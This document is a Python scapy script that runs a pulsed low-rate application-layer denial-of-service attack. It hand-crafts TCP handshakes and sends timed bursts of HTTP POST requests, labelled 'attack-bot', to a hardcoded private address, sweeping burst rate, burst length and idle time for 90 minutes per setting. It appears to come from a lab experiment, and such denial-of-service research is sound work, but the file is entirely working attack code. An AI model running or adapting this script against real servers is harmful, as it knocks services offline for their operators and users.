#!/usr/bin/env python3
from scapy.all import *
import random
import time

# --------------------------
# Perform TCP 3-way handshake
# --------------------------
def tcp_handshake(target_ip, target_port):
    sport = random.randint(1024, 65535)
    syn = IP(dst=target_ip) / TCP(sport=sport, dport=target_port, flags="S", seq=1000)
    synack = sr1(syn, timeout=1, verbose=False)

    if synack is None:
        print("[!] No SYN/ACK received — server did not respond.")
        return None, None, None

    ack = IP(dst=target_ip) / TCP(
        sport=sport,
        dport=target_port,
        flags="A",
        seq=synack.ack,
        ack=synack.seq + 1
    )
    send(ack, verbose=False)

    return sport, synack.seq + 1, synack.ack

# --------------------------
# Send real HTTP request
# --------------------------
def send_http_request(target_ip, target_port, method="GET"):
    sport, server_seq, client_seq = tcp_handshake(target_ip, target_port)
    if sport is None:
        return

    if method == "POST":
        payload = (
            "POST / HTTP/1.1\r\n"
            f"Host: {target_ip}\r\n"
            "User-Agent: attack-bot/1.0\r\n"
            "Content-Length: 20\r\n"
            "Connection: keep-alive\r\n\r\n"
            "AAAAAAAAAAAAAAAAAAAA"
        )
    else:  # GET
        payload = (
            "GET /index.html HTTP/1.1\r\n"
            f"Host: {target_ip}\r\n"
            "User-Agent: attack-bot/1.0\r\n"
            "Connection: keep-alive\r\n\r\n"
        )

    http_pkt = (
        IP(dst=target_ip)
        / TCP(sport=sport, dport=target_port, flags="PA", seq=client_seq, ack=server_seq)
        / payload
    )

    send(http_pkt, verbose=False)
    print(f"[+] Sent REAL HTTP {method} request from port {sport}")

# --------------------------
# L7 Burst Generator (with attack duration)
# --------------------------
def l7_ldos(target_ip, target_port, R, L, idle, attack_duration):
    """
    R = burst rate (req/sec)
    L = burst time (seconds)
    idle = silent period (seconds)
    attack_duration = total attack run time (seconds)
    """

    print(f"\n[⚡] L7 Attack started. Duration = {attack_duration} sec")
    start_time = time.time()

    while True:

        # stop entire attack when duration reached
        if time.time() - start_time >= attack_duration:
            print("[✔] Attack duration completed.")
            break

        # burst phase
        burst_start = time.time()
        while time.time() - burst_start < L:
            send_http_request(target_ip, target_port, method="POST")
            time.sleep(1 / R)

        # idle phase
        print("[L7] Idle...")
        time.sleep(idle)


# --------------------------
# Main
# --------------------------
def main():
    target_ip = "10.0.0.35"
    target_port = 80

    R_values = [15, 20, 25, 30, 35, 60, 100]
    L_values = [0.1, 0.2]
    idle_values = [1.0, 2.0]
    attack_duration = 5400

    print(f"\n=== GLOBAL ATTACK TIME: {attack_duration} seconds ===")

    for R in R_values:
        for L in L_values:
            for idle in idle_values:
                print(f"\n=== Running L7 burst: R={R}, L={L}, idle={idle} ===")
                l7_ldos(target_ip, target_port, R, L, idle, attack_duration)


if __name__ == "__main__":
    main()

